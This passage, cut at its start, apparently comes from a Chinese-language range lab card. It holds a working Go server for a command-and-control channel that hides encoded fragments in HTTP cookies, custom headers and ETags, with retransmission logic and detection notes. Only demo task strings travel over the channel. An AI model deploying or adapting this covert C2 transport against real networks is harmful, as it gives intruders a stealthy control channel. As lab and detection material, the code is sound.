		return nil, fmt.Errorf("BOM, invalid UTF-8 or oversize JSON")
	}
	dec := json.NewDecoder(strings.NewReader(string(data)))
	tok, err := dec.Token()
	if err != nil || tok != json.Delim('{') {
		return nil, fmt.Errorf("top-level is not an object")
	}
	out := make(map[string]json.RawMessage)
	for dec.More() {
		keyTok, err := dec.Token()
		if err != nil {
			return nil, err
		}
		key, ok := keyTok.(string)
		if !ok {
			return nil, fmt.Errorf("object key is not a string")
		}
		if _, dup := out[key]; dup {
			return nil, fmt.Errorf("duplicate key: %s", key)
		}
		var raw json.RawMessage
		if err := dec.Decode(&raw); err != nil {
			return nil, err
		}
		out[key] = raw
	}
	if _, err := dec.Token(); err != nil {
		return nil, err
	}
	if dec.More() {
		return nil, fmt.Errorf("trailing content")
	}
	return out, nil
}

func jsonString(raw json.RawMessage) (string, bool) {
	var s string
	if string(raw) == "null" || json.Unmarshal(raw, &s) != nil {
		return "", false
	}
	return s, true
}

func jsonInt(raw json.RawMessage) (int, bool) {
	var n int
	if string(raw) == "null" || json.Unmarshal(raw, &n) != nil {
		return 0, false
	}
	return n, true
}
```
条件：见卡头前提；本段仅有类型、常量与 JSON 解析函数，不读取文件、不监听端口。
检测/噪声：无独立行为，随主流程（配置合并与请求处理）触发；JSON 解析失败仅由调用方记 `fatal`。

### 8. Go 服务端四层配置合并

本段实现 `loadConfig`：先确定 `--config` > `CSKF_CONFIG` > 默认 `./cskf.json` 的入口，再按 JSON < `CSKF_*` 环境变量 < 命令行的优先级合并，最后交给下一分段的 `validateConfig` 校验；`<TEST_XOR_KEY>` 仅从环境变量或本地配置注入，无构建期默认值。

```go
// 头部Cookie隐写通道.go 第 2/6 段：四层配置合并
// loadConfig：按 JSON < 环境变量 < 命令行合并配置并校验；任何失败返回带短码的 CardError。
func loadConfig(args []string) (Config, error) {
	c := Config{Host: "127.0.0.1", Port: 8443, URI: "/api/v1/headercookie", SID: "a1b2c3d4e5f60718",
		CookieName: "lab_s", HeaderName: "Lab-Transport", ChunkChars: 128, LogLevel: "INFO", ConfigPath: defaultConfigPath}
	// 第一遍只确定配置文件入口：--config 高于 CSKF_CONFIG 高于编译期默认值。
	for i := 0; i < len(args); i++ {
		if args[i] == "--config" && i+1 < len(args) {
			c.ConfigPath, c.ConfigExplicit = args[i+1], true
		}
	}
	if env := os.Getenv("CSKF_CONFIG"); env != "" && !c.ConfigExplicit {
		c.ConfigPath, c.ConfigExplicit = env, true
	}
	// 读取 JSON 文件层；显式指定但缺失按 E_ARG，默认路径缺失则跳过。
	data, err := os.ReadFile(c.ConfigPath)
	if err == nil {
		kv, e := strictJSONObject(data)
		if e != nil {
			return c, &CardError{3, "E_JSON", "config JSON invalid"}
		}
		assign := func(key string, dst *string) {
			if raw, ok := kv[key]; ok {
				v, good := jsonString(raw)
				if !good {
					err = &CardError{3, "E_VERIFY", "field type mismatch: " + key}
					return
				}
				*dst = v
			}
		}
		assign("c2_host", &c.Host)
		assign("uri", &c.URI)
		assign("session_id", &c.SID)
		assign("cookie_name", &c.CookieName)
		assign("header_name", &c.HeaderName)
		assign("log_level", &c.LogLevel)
		assign("test_xor_key", &c.XORKey)
		if err != nil {
			return c, err
		}
		if raw, ok := kv["c2_port"]; ok {
			v, good := jsonInt(raw)
			if !good {
				return c, &CardError{3, "E_VERIFY", "c2_port type mismatch"}
			}
			c.Port = v
		}
		if raw, ok := kv["chunk_chars"]; ok {
			v, good := jsonInt(raw)
			if !good {
				return c, &CardError{3, "E_VERIFY", "chunk_chars type mismatch"}
			}
			c.ChunkChars = v
		}
	} else if c.ConfigExplicit {
		return c, &CardError{1, "E_ARG", "explicit config not found"}
	}
	// 环境变量层：<TEST_XOR_KEY> 仅测试占位，无编译期默认宏。
	envStr := map[string]*string{"CSKF_C2_HOST": &c.Host, "CSKF_URI": &c.URI, "CSKF_SESSION_ID": &c.SID,
		"CSKF_COOKIE_NAME": &c.CookieName, "CSKF_HEADER_NAME": &c.HeaderName,
		"CSKF_LOG_LEVEL": &c.LogLevel, "CSKF_TEST_XOR_KEY": &c.XORKey}
	for k, dst := range envStr {
		if v := os.Getenv(k); v != "" {
			*dst = v
		}
	}
	if v := os.Getenv("CSKF_C2_PORT"); v != "" {
		n, e := strconv.Atoi(v)
		if e != nil {
			return c, &CardError{3, "E_VERIFY", "CSKF_C2_PORT not integer"}
		}
		c.Port = n
	}
	if v := os.Getenv("CSKF_CHUNK_CHARS"); v != "" {
		n, e := strconv.Atoi(v)
		if e != nil {
			return c, &CardError{3, "E_VERIFY", "CSKF_CHUNK_CHARS not integer"}
		}
		c.ChunkChars = n
	}
	// 命令行层：按参数名逐项覆盖，未知参数或缺值按 E_ARG 退出。
	for i := 0; i < len(args); i++ {
		key := args[i]
		if key == "--help" || key == "--selftest" {
			if key == "--help" {
				c.Help = true
			} else {
				c.Selftest = true
			}
			continue
		}
		valueOpts := map[string]bool{"--config": true, "--host": true, "--port": true, "--uri": true,
			"--session-id": true, "--cookie-name": true, "--header-name": true, "--chunk-chars": true,
			"--log-level": true, "--drop-down-frag": true}
		if !valueOpts[key] || i+1 >= len(args) {
			return c, &CardError{1, "E_ARG", "unknown option or missing value"}
		}
		val := args[i+1]
		i++
		switch key {
		case "--config":
			c.ConfigPath = val
		case "--host":
			c.Host = val
		case "--uri":
			c.URI = val
		case "--session-id":
			c.SID = val
		case "--cookie-name":
			c.CookieName = val
		case "--header-name":
			c.HeaderName = val
		case "--log-level":
			c.LogLevel = val
		default:
			n, e := strconv.Atoi(val)
			if e != nil {
				return c, &CardError{1, "E_ARG", key + " not integer"}
			}
			switch key {
			case "--port":
				c.Port = n
			case "--chunk-chars":
				c.ChunkChars = n
			case "--drop-down-frag":
				c.DropDownFrag = n
			}
		}
	}
	return validateConfig(c)
}
```
条件：见卡头前提；本段另需当前用户可读配置文件，`<TEST_XOR_KEY>` 建议仅由 `CSKF_TEST_XOR_KEY` 在当前会话临时注入。
检测/噪声：无独立网络行为；失败时 `fatal` 日志只含短码与原因，不打印配置原文、密钥或头值。

### 9. 服务端日志辅助与一致的编码管线

本段实现与客户端完全一致的 D02 JSON Lines 日志、FNV-1a 摘要、模式位 + 测试 XOR + base64url 无填充编解码、`<seq>.<b64>` 拆包和 ETag token 编解码。Go 标准库 `base64.RawURLEncoding` 直接提供无填充 base64url，`Strict()` 拒绝非规范尾位。

```go
// 头部Cookie隐写通道.go 第 3/6 段：日志辅助与一致的编码管线
// 输入：演示文本、<TEST_XOR_KEY>、起始 seq、<CHUNK_CHARS>、ETag token；输出：分片或还原文本。
// 失败分支：非法 base64url、模式位、seq 连续性或 token 结构均返回 E_VERIFY/E_FRAG 错误。
func utcNow() string { return time.Now().UTC().Format("2006-01-02T15:04:05.000Z") }

func escJSON(s string) string {
	b, _ := json.Marshal(s)
	return string(b)
}

// logEvent：输出 D02 第 4 节 JSON Lines 到 stderr；不打印 Cookie、ETag、If-None-Match 或密钥。
func logEvent(level, event, sid, taskID, msg, errText, remote string, rc, bytes int) {
	if len(msg) > 256 {
		msg = msg[:256]
	}
	line := fmt.Sprintf("{\"ts\":\"%s\",\"level\":\"%s\",\"component\":\"header-cookie-server\","+
		"\"event\":\"%s\",\"session_id\":\"%s\",\"task_id\":\"%s\",\"rc\":%d,\"msg\":%s",
		utcNow(), level, event, escJSON(sid), escJSON(taskID), rc, escJSON(msg))
	if errText != "" {
		line += ",\"err\":" + escJSON(errText)
	}
	if remote != "" {
		line += ",\"remote_addr\":" + escJSON(remote)
	}
	if bytes >= 0 {
		line += fmt.Sprintf(",\"bytes\":%d", bytes)
	}
	fmt.Fprintln(os.Stderr, line+"}")
}

// fnv1a8：求 FNV-1a 64 位摘要并取前 8 位十六进制，供 ETag token 与日志关联使用。
func fnv1a8(s string) string {
	h := fnv.New64a()
	_, _ = h.Write([]byte(s))
	return fmt.Sprintf("%08x", h.Sum64()>>32)
}

func nextSeq(s uint32) uint32 {
	if s >= seqMax {
		return 1
	}
	return s + 1
}

func xorBytes(in []byte, key string) []byte {
	if key == "" {
		return in
	}
	out := append([]byte(nil), in...)
	for i := range out {
		out[i] ^= key[i%len(key)]
	}
	return out
}

// Fragment：一个分片；Seq 为 1..65535 循环序号，B64 为 base64url 无填充片段。
type Fragment struct {
	Seq uint32
	B64 string
}

// encodeFragments：模式位 + 测试 XOR + base64url 后按 chunkChars 切片并分配循环 seq。
func encodeFragments(plain, key string, seqStart uint32, chunkChars int) []Fragment {
	mode := byte(0)
	body := []byte(plain)
	if key != "" {
		mode = 1
		body = xorBytes(body, key)
	}
	framed := append([]byte{mode}, body...)
	b64 := base64.RawURLEncoding.EncodeToString(framed)
	var out []Fragment
	seq := seqStart
	for i := 0; i < len(b64); i += chunkChars {
		end := i + chunkChars
		if end > len(b64) {
			end = len(b64)
		}
		out = append(out, Fragment{Seq: seq, B64: b64[i:end]})
		seq = nextSeq(seq)
	}
	return out
}

func parseCell(cell string) (uint32, string, error) {
	dot := strings.IndexByte(cell, '.')
	if dot <= 0 || dot+1 >= len(cell) || len(cell) > 4096 {
		return 0, "", fmt.Errorf("E_FRAG: malformed cell")
	}
	num, b64 := cell[:dot], cell[dot+1:]
	if len(num) > 5 || strings.ContainsAny(b64, ".=") {
		return 0, "", fmt.Errorf("E_FRAG: malformed seq or base64")
	}
	v, err := strconv.ParseUint(num, 10, 32)
	if err != nil || v == 0 || v > seqMax {
		return 0, "", fmt.Errorf("E_FRAG: seq out of range")
	}
	return uint32(v), b64, nil
}

// decodeFragments：按 seq 升序验证 1..65535 循环连续后拼接解码，逆测试 XOR 还原明文。
func decodeFragments(frags []Fragment, key string) (string, error) {
	if len(frags) == 0 {
		return "", fmt.Errorf("E_FRAG: empty fragment set")
	}
	sort.Slice(frags, func(i, j int) bool { return frags[i].Seq < frags[j].Seq })
	seen := make(map[uint32]bool, len(frags))
	var b64 strings.Builder
	expected := frags[0].Seq
	for _, f := range frags {
		if f.Seq != expected {
			if seen[f.Seq] {
				return "", fmt.Errorf("E_FRAG: duplicate seq %d", f.Seq)
			}
			return "", fmt.Errorf("E_FRAG: missing seq %d", expected)
		}
		seen[f.Seq] = true
		b64.WriteString(f.B64)
		expected = nextSeq(f.Seq)
	}
	framed, err := base64.RawURLEncoding.Strict().DecodeString(b64.String())
	if err != nil || len(framed) == 0 {
		return "", fmt.Errorf("E_VERIFY: base64url decode failed")
	}
	mode := framed[0]
	if mode > 1 || (mode == 1 && key == "") {
		return "", fmt.Errorf("E_VERIFY: mode byte invalid")
	}
	return string(xorBytes(framed[1:], key)), nil
}

// encodeEtagToken / decodeEtagToken：ETag 明文 token 为 "sid|down_round|total|have|hash8"。
func encodeEtagToken(sid string, round, total, have uint32, hash8 string) string {
	raw := fmt.Sprintf("%s|%d|%d|%d|%s", sid, round, total, have, hash8)
	return base64.RawURLEncoding.EncodeToString([]byte(raw))
}

func decodeEtagToken(token, sid string) (round, total, have uint32, err error) {
	raw, e := base64.RawURLEncoding.Strict().DecodeString(token)
	if e != nil {
		return 0, 0, 0, fmt.Errorf("E_FRAG: invalid ETag base64url")
	}
	parts := strings.Split(string(raw), "|")
	if len(parts) != 5 || parts[0] != sid || len(parts[4]) != 8 {
		return 0, 0, 0, fmt.Errorf("E_FRAG: ETag session or layout mismatch")
	}
	r, e1 := strconv.ParseUint(parts[1], 10, 32)
	t, e2 := strconv.ParseUint(parts[2], 10, 32)
	h, e3 := strconv.ParseUint(parts[3], 10, 32)
	if e1 != nil || e2 != nil || e3 != nil || r == 0 || t == 0 || h > t {
		return 0, 0, 0, fmt.Errorf("E_FRAG: ETag counters invalid")
	}
	return uint32(r), uint32(t), uint32(h), nil
}
```
条件：见卡头前提；本段另需两端 `<CHUNK_CHARS>`、`<COOKIE_NAME>` 与 `<TEST_XOR_KEY>` 一致。
检测/噪声：纯内存计算，无独立网络行为；base64url 高熵与 `seq.` 前缀通过主流程的 `Set-Cookie`/`ETag` 暴露。

### 10. 服务端配置校验、请求头预算与按 seq 重组

本段先完成 `validateConfig` 的最终校验，再按 `<COOKIE_NAME>` 或 `X-<HEADER_NAME>` 从请求头提取 `<seq>.<b64>` 分片并核对单 Cookie 4096 字节与总头 16 KiB 预算；`reassemble` 检查序号连续性、重复冲突及 `seq` 回绕，非法时返回 `E_FRAG` 让客户端重传。

```go
// 头部Cookie隐写通道.go 第 4/6 段：配置校验、请求头预算与按 seq 重组
// 输入：合并后的 Config、*http.Request、Fragment 列表、ServerState；输出：合法配置或分片与明文。
// 失败分支：格式越界 E_ARG；头超预算 E_FRAME(413)；缺片、重复、seq 回绕 E_FRAG(409)。
func validateConfig(c Config) (Config, error) {
	switch c.LogLevel {
	case "DEBUG", "INFO", "WARN", "ERROR":
	default:
		return c, &CardError{1, "E_ARG", "log_level invalid"}
	}
	if c.Host == "" || len(c.Host) > 253 || strings.ContainsAny(c.Host, " :/?#") {
		return c, &CardError{1, "E_ARG", "c2_host invalid"}
	}
	if c.Port < 1 || c.Port > 65535 {
		return c, &CardError{1, "E_ARG", "c2_port out of range"}
	}
	if len(c.URI) < 1 || len(c.URI) > 256 || c.URI[0] != '/' || strings.Contains(c.URI, "//") ||
		strings.IndexFunc(c.URI, func(r rune) bool {
			return !(r >= 'A' && r <= 'Z' || r >= 'a' && r <= 'z' || r >= '0' && r <= '9' || strings.ContainsRune("._~/-", r))
		}) >= 0 {
		return c, &CardError{1, "E_ARG", "uri invalid"}
	}
	if len(c.SID) != 16 || strings.IndexFunc(c.SID, func(r rune) bool {
		return !(r >= '0' && r <= '9' || r >= 'a' && r <= 'f')
	}) >= 0 {
		return c, &CardError{1, "E_ARG", "session_id invalid"}
	}
	okName := func(s, chars string) bool {
		return len(s) >= 1 && len(s) <= 64 && strings.IndexFunc(s, func(r rune) bool {
			return !strings.ContainsRune(chars, r)
		}) < 0
	}
	if !okName(c.CookieName, "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789_-") ||
		!okName(c.HeaderName, "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-") {
		return c, &CardError{1, "E_ARG", "cookie_name or header_name invalid"}
	}
	if c.ChunkChars < 32 || c.ChunkChars > 1024 || c.DropDownFrag < 0 || c.DropDownFrag > 32 || len(c.XORKey) > 64 {
		return c, &CardError{1, "E_ARG", "chunk_chars, drop_down_frag or test_xor_key out of range"}
	}
	return c, nil
}

// ServerState：进程内单会话状态；mu 保护跨请求的 lastSeq/downRound/taskNo。
type ServerState struct {
	mu        sync.Mutex
	lastSeq   uint32 // 上一轮成功重组的上行最大 seq，用于回绕/重放判定
	downRound uint32 // 下行 ETag 轮次（1..65535 循环）
	taskNo    uint32 // 演示任务序号，不解释执行任务内容
}

func totalHeaderBytes(h http.Header) int {
	n := 0
	for k, vs := range h {
		for _, v := range vs {
			n += len(k) + len(v) + 4
		}
	}
	return n
}

// extractFragments：按通道从 Cookie 或 X-<HEADER_NAME> 拆片并做长度预算校验。
func extractFragments(r *http.Request, c Config) ([]Fragment, error) {
	if totalHeaderBytes(r.Header) > maxHeaderBytes {
		return nil, fmt.Errorf("E_FRAME: request headers exceed 16KiB")
	}
	var items []string
	useHeader := r.Header.Get("X-"+c.HeaderName) != ""
	if useHeader {
		// 自定义头通道：按逗号拆分多个 "<seq>.<b64>" 项。
		for _, v := range r.Header.Values("X-" + c.HeaderName) {
			items = append(items, strings.Split(v, ",")...)
		}
	} else {
		// Cookie 通道：按分号拆分键值对，只取名称为 <COOKIE_NAME> 的项。
		for _, v := range r.Header.Values("Cookie") {
			items = append(items, strings.Split(v, ";")...)
		}
	}
	var out []Fragment
	prefix := c.CookieName + "="
	for _, raw := range items {
		cell := strings.TrimSpace(raw)
		if !useHeader {
			if !strings.HasPrefix(cell, prefix) {
				continue // 忽略浏览器其他业务 Cookie
			}
			cell = strings.TrimPrefix(cell, prefix)
		}
		seq, b64, err := parseCell(cell)
		if err != nil {
			return nil, err
		}
		if len(b64) > c.ChunkChars+2 || len(cell) > maxCookieBytes {
			return nil, fmt.Errorf("E_FRAME: fragment exceeds chunk or cookie budget")
		}
		out = append(out, Fragment{Seq: seq, B64: b64})
	}
	return out, nil
}

// reassemble：校验序号连续与回绕边界，解码后推进 lastSeq；失败返回 E_FRAG 触发客户端重传。
func reassemble(frags []Fragment, c Config, st *ServerState) (string, error) {
	if len(frags) == 0 {
		return "", fmt.Errorf("E_FRAG: no channel fragments found")
	}
	sort.Slice(frags, func(i, j int) bool { return frags[i].Seq < frags[j].Seq })
	seen := make(map[uint32]bool, len(frags))
	expected := frags[0].Seq
	for _, f := range frags {
		if f.Seq != expected {
			if seen[f.Seq] {
				return "", fmt.Errorf("E_FRAG: duplicate seq %d", f.Seq)
			}
			return "", fmt.Errorf("E_FRAG: missing seq %d; retransmit", expected)
		}
		seen[f.Seq] = true
		expected = nextSeq(f.Seq)
	}
	st.mu.Lock()
	last := st.lastSeq
	st.mu.Unlock()
	// 允许 65535→1 的正常回绕；其余 seq 倒退视为重放或异常回绕，要求重传。
	if last > 0 && frags[0].Seq <= last && !(frags[0].Seq == 1 && last >= seqMax-3) {
		return "", fmt.Errorf("E_FRAG: seq wraparound or replay; retransmit")
	}
	plain, err := decodeFragments(frags, c.XORKey)
	if err != nil {
		return "", err
	}
	if len(plain) > 256 || strings.ContainsAny(plain, "\r\n") {
		return "", fmt.Errorf("E_VERIFY: uplink demo text invalid")
	}
	st.mu.Lock()
	st.lastSeq = frags[len(frags)-1].Seq
	st.mu.Unlock()
	return plain, nil
}
```
条件：见卡头前提；本段另需请求头携带精确命名的 `<COOKIE_NAME>` 或 `X-<HEADER_NAME>` 分片，两端 `<CHUNK_CHARS>` 一致。
检测/噪声：缺片与回绕均回 `409` + `E_FRAG` 错误信封并在代理日志留下同一 `uid` 的短时重复请求；日志 `frag.missing` 只记缺失序号，不记头值。

### 11. 服务端下行 Set-Cookie 生成与 ETag 确认判定

本段按 16 KiB 响应头预算生成下行分片与 `ETag: "<b64>"` token，并解析下一轮 `If-None-Match`：`have < total` 或 token 缺失表示上一轮下行缺片，触发整批重发；`have == total` 表示客户端已确认。测试旋钮 `--drop-down-frag` 故意制造缺片以验证该分支。

```go
// 头部Cookie隐写通道.go 第 5/6 段：下行 Set-Cookie 生成与 ETag 确认判定
// 输入：Config、ServerState、If-None-Match 原值；输出：下行分片、ETag token、演示文本、重发/确认标记。
// 失败分支：ETag token 会话不符、轮次异常跃迁或回绕返回 E_FRAG(409)。
func handleEtag(raw string, c Config, st *ServerState) (resend, ack bool, err error) {
	token := strings.Trim(strings.TrimSpace(raw), "\"")
	if token == "" {
		return true, false, nil // 客户端未回传 If-None-Match：按未确认处理，重发下行
	}
	round, total, have, err := decodeEtagToken(token, c.SID)
	if err != nil {
		return false, false, err
	}
	st.mu.Lock()
	cur := st.downRound
	st.mu.Unlock()
	if round != cur {
		return false, false, fmt.Errorf("E_FRAG: ETag round mismatch or wraparound; retransmit")
	}
	if have < total {
		return true, false, nil // have<total 明确表示上一轮下行分片未发全
	}
	return false, true, nil
}

// buildDownlink：生成内存演示任务描述并编码为 Set-Cookie 分片与 ETag token。
// 预算不足或 --drop-down-frag 生效时，token 内 have 小于 total，客户端下一轮回传后触发重发。
func buildDownlink(c Config, st *ServerState) ([]Fragment, string, string, int, int) {
	st.mu.Lock()
	st.taskNo = nextSeq(st.taskNo)
	st.downRound = nextSeq(st.downRound)
	taskNo, round := st.taskNo, st.downRound
	st.mu.Unlock()
	plain := fmt.Sprintf("demo-task-%d", taskNo)
	frags := encodeFragments(plain, c.XORKey, 1, c.ChunkChars)
	total := len(frags)
	budget := (maxHeaderBytes - 2048) / (len(c.CookieName) + 1 + c.ChunkChars + 4)
	if budget > 32 {
		budget = 32
	}
	if budget < 1 {
		budget = 1
	}
	have := total
	// 靶场缺片测试：移除第 N 片并在 token 中保留原始 total，使 have<total。
	if c.DropDownFrag > 0 && total > 1 {
		idx := c.DropDownFrag - 1
		if idx >= total {
			idx = total - 1
		}
		frags = append(frags[:idx], frags[idx+1:]...)
		have = len(frags)
	}
	if len(frags) > budget {
		frags = frags[:budget]
		have = budget
	}
	token := encodeEtagToken(c.SID, round, uint32(total), uint32(have), fnv1a8(plain))
	return frags, token, plain, total, have
}
```
条件：见卡头前提；`If-None-Match` 须为上一轮 `ETag` 去引号后的 base64url token；本段不访问磁盘或外部服务。
检测/噪声：每轮响应均带 `ETag`，下一轮请求带 `If-None-Match`，形成高频往返；`etag.sent`/`etag.ack`/`etag.resend` 日志只记 `down_round`、`have/total` 与摘要，不记 token 原值。

### 12. 服务端 HTTP handler、错误信封与优雅关停

本段注册 `<URI>` 路由、把错误短码映射为 D02/D03 HTTP 状态码与 `error` 信封，按 `Set-Cookie` 与 `ETag` 写出空响应体；`--selftest` 只做内存编解码自检，`main` 绑定回环端口并响应 SIGINT/SIGTERM 优雅关停。

```go
// 头部Cookie隐写通道.go 第 6/6 段：HTTP handler、错误信封、只读自检与 main
// 输入：GET <URI> 请求头、Config、ServerState；输出：200 空体 + Set-Cookie/ETag，或 4xx error 信封。
// 失败分支：缺片/回绕 409 E_FRAG；头超限 413 E_FRAME；非法编码 400 E_VERIFY；退出码按 D02 0–4。
var errStatus = map[string]struct{ code, httpStatus int }{
	"E_ARG":     {1, 400},
	"E_NOT_FOUND": {1, 404},
	"E_NET":     {2, 503},
	"E_TIMEOUT": {2, 409},
	"E_RATE_LIMIT": {2, 429},
	"E_INTERNAL": {2, 503},
	"E_VERIFY":  {3, 400},
	"E_FRAME":   {3, 413},
	"E_JSON":    {3, 400},
	"E_FRAG":    {3, 409},
	"E_AUTH":    {4, 401},
	"E_PERM":    {4, 401},
}

// writeError：输出 D02 第 5.2 节 / D03 第 6 节 error 信封；data 为单行说明，不含头值与密钥。
func writeError(w http.ResponseWriter, c Config, msg string) {
	short, detail := "E_INTERNAL", msg
	if i := strings.Index(msg, ":"); i > 0 {
		candidate := msg[:i]
		if _, ok := errStatus[candidate]; ok {
			short, detail = candidate, strings.TrimSpace(msg[i+1:])
		}
	}
	meta := errStatus[short]
	w.Header().Set("Content-Type", "application/json;charset=utf-8")
	w.Header().Set("Cache-Control", "no-store")
	w.WriteHeader(meta.httpStatus)
	body := fmt.Sprintf("{\"v\":1,\"type\":\"error\",\"sid\":\"%s\",\"tid\":\"\",\"seq\":0,\"total\":1,"+
		"\"enc\":\"plain\",\"ts\":\"%s\",\"rc\":%d,\"err\":\"%s\",\"data\":%s}\n",
		c.SID, utcNow(), meta.code, short, escJSON(detail))
	_, _ = w.Write([]byte(body))
}

// newHandler：单路由处理函数；完整走完 ETag 判定 → 拆片重组 → 下行生成 → 响应头写出。
func newHandler(c Config, st *ServerState) http.HandlerFunc {
	return func(w http.ResponseWriter, r *http.Request) {
		if r.Method != http.MethodGet {
			writeError(w, c, "E_ARG: GET required")
			return
		}
		// 请求体应为空；若非空按 E_FRAME 拒绝，避免通道借体传输规避头字段观测。
		body, _ := io.ReadAll(io.LimitReader(r.Body, 1024))
		if len(body) > 0 {
			writeError(w, c, "E_FRAME: request body must be empty")
			return
		}
		resend, ack, err := handleEtag(r.Header.Get("If-None-Match"), c, st)
		if err != nil {
			logEvent("WARN", "etag.invalid", c.SID, "", err.Error(), err.Error(), r.RemoteAddr, 3, -1)
			writeError(w, c, err.Error())
			return
		}
		if ack {
			logEvent("INFO", "etag.ack", c.SID, "", "previous downlink acknowledged", "", r.RemoteAddr, 0, -1)
		}
		if resend {
			logEvent("INFO", "etag.resend", c.SID, "", "retransmitting downlink on missing If-None-Match", "", r.RemoteAddr, 0, -1)
		}
		frags, err := extractFragments(r, c)
		if err == nil {
			_, err = reassemble(frags, c, st)
		}
		if err != nil {
			logEvent("WARN", "frag.missing", c.SID, "", "uplink fragments rejected", err.Error(), r.RemoteAddr, 3, -1)
			writeError(w, c, err.Error())
			return
		}
		down, token, plain, total, have := buildDownlink(c, st)
		for _, f := range down {
			// 每片一个 Set-Cookie；单 name=value 已按 cookie 预算约束，通常远小于 4096 字节。
			w.Header().Add("Set-Cookie", c.CookieName+"="+strconv.FormatUint(uint64(f.Seq), 10)+"."+f.B64)
		}
		w.Header().Set("ETag", "\""+token+"\"")
		w.Header().Set("Cache-Control", "no-store")
		w.Header().Set("Content-Type", "application/octet-stream")
		w.Header().Set("Content-Length", "0")
		w.WriteHeader(http.StatusOK)
		logEvent("INFO", "uplink.reassembled", c.SID, "", "channel fragments reassembled", "", r.RemoteAddr, 0, len(plain))
		logEvent("INFO", "etag.sent", c.SID, "", fmt.Sprintf("downlink have=%d/%d cookies=%d", have, total, len(down)),
			"", r.RemoteAddr, 0, -1)
	}
}

// runSelftest：只读校验配置与内存编解码；不监听端口、不写文件、不产生网络事件。
func runSelftest(c Config) error {
	plain := "demo|selftest"
	frags := encodeFragments(plain, c.XORKey, 1, c.ChunkChars)
	back, err := decodeFragments(frags, c.XORKey)
	if err != nil || back != plain {
		return &CardError{3, "E_VERIFY", "in-memory codec selftest failed"}
	}
	fmt.Printf("selftest ok: host=%s port=%d uri=%s frags=%d no_network=1\n", c.Host, c.Port, c.URI, len(frags))
	return nil
}

// main：加载配置并分流 --help/--selftest/服务主循环，统一记录 fatal 与 D02 退出码 0–4。
func main() {
	c, err := loadConfig(os.Args[1:])
	if err != nil {
		ce := &CardError{2, "E_INTERNAL", err.Error()}
		if x, ok := err.(*CardError); ok {
			ce = x
		}
		logEvent("ERROR", "fatal", c.SID, "", "aborted", ce.Short+": "+ce.Detail, "", ce.Code, -1)
		os.Exit(ce.Code)
	}
	if c.Help {
		fmt.Println("R-C2X-56 server: --config --host --port --uri --drop-down-frag N --selftest")
		return
	}
	logEvent("INFO", "config.loaded", c.SID, "",
		fmt.Sprintf("config loaded: log_level=%s chunk_chars=%d cookie_name=%s", c.LogLevel, c.ChunkChars, c.CookieName),
		"", "", 0, -1)
	if c.Selftest {
		if err := runSelftest(c); err != nil {
			ce := err.(*CardError)
			logEvent("ERROR", "fatal", c.SID, "", "selftest failed", ce.Short+": "+ce.Detail, "", ce.Code, -1)
			os.Exit(ce.Code)
		}
		return
	}
	st := &ServerState{}
	srv := &http.Server{
		Addr:              fmt.Sprintf("%s:%d", c.Host, c.Port),
		Handler:           http.NewServeMux(),
		ReadHeaderTimeout: 5 * time.Second,
		WriteTimeout:      10 * time.Second,
		IdleTimeout:       30 * time.Second,
	}
	srv.Handler.(*http.ServeMux).HandleFunc(c.URI, newHandler(c, st))
	ln, err := net.Listen("tcp", srv.Addr)
	if err != nil {
		short := "E_NET"
		code := 2
		if strings.Contains(strings.ToLower(err.Error()), "permission denied") {
			short, code = "E_PERM", 4
		}
		logEvent("ERROR", "fatal", c.SID, "", "listen failed", short+": "+err.Error(), "", code, -1)
		os.Exit(code)
	}
	sig := make(chan os.Signal, 1)
	signal.Notify(sig, os.Interrupt, syscall.SIGTERM)
	go func() {
		<-sig
		ctx, cancel := context.WithTimeout(context.Background(), 5*time.Second)
		defer cancel()
		_ = srv.Shutdown(ctx)
	}()
	logEvent("INFO", "server.start", c.SID, "", "listener ready", "", "", 0, -1)
	if err := srv.Serve(ln); err != nil && err != http.ErrServerClosed {
		logEvent("ERROR", "fatal", c.SID, "", "serve failed", "E_INTERNAL: "+err.Error(), "", 2, -1)
		os.Exit(2)
	}
	logEvent("INFO", "server.stop", c.SID, "", "server stopped gracefully", "", "", 0, -1)
}
```
条件：见卡头前提；本段另需 `<C2_HOST>:<C2_PORT>` 未被占用且允许当前进程绑定，路由精确匹配 `<URI>`。
检测/噪声：响应恒为空体 + `Set-Cookie`/`ETag`，`409` 时返回 D03 `error` 信封；日志 `server.start`/`server.stop`/`etag.sent` 不打印头值与密钥。

## 预期行为与失败分支

| 情况 | 程序行为 | 退出码 | 短码/日志 |
| --- | --- | --- | --- |
| `--help` | 打印用法，不解析配置、不联网、不监听 | 0 | `E_OK` |
| `--selftest`（两端） | 只读四层配置合并 + 内存编码/解码往返，`stdout` 输出 `no_network=1`；不建连、不绑定端口、不写文件 | 0 | `E_OK`（`config.loaded`） |
| 正常 `cookie` 通道往返 | 客户端以 `Cookie: <COOKIE_NAME>=<seq>.<b64>` 上行；服务端按名拆片、按 seq 重组并回 `Set-Cookie` + `ETag`；客户端下一轮带 `If-None-Match` 并确认 | 0（完成 `--rounds` 轮） | `E_OK`（`uplink.sent`/`uplink.reassembled`/`etag.sent`/`downlink.complete`/`etag.ack`） |
| 正常 `header` 通道往返 | 同上，但上行头为 `X-<HEADER_NAME>: <seq>.<b64>`，逗号合并；服务端按该头拆片并仍以 `Set-Cookie`/`ETag` 下发 | 0 | `E_OK`（同组事件） |
| 上行缺片（客户端 `--drop-frag N`） | 服务端按 seq 检测缺失序号，回 `409` + `E_FRAG` 错误信封；客户端记 `uplink.retransmit` 并以新 `seq` 重发同一轮，最多 3 次 | 0 或 3 | `E_FRAG`（`frag.missing`/`uplink.retransmit`） |
| `seq` 回绕（客户端 `--force-wrap`） | 从 65534 起发，65535→1 的正常回绕被服务端接受；非预期的序号倒退/重放回 `409` `E_FRAG`，客户端重传 | 0 或 3 | `E_FRAG`（`uplink.retransmit`/`frag.missing`） |
| 下行缺片（服务端 `--drop-down-frag N`） | 服务端少发一片并在 ETag token 写 `have < total`；客户端检测本地缺口、本轮不发 `If-None-Match` 并记 `downlink.missing`；服务端 `etag.resend` 重发整批 | 0 | `E_FRAG` 级别告警（`downlink.missing`/`etag.resend`） |
| ETag token 会话不符或 `down_round` 异常跃迁/回绕 | 服务端回 `409` `E_FRAG`，不推进任务队列 | 0（客户端按 `E_FRAG` 处理） | `E_FRAG`（`etag.invalid`） |
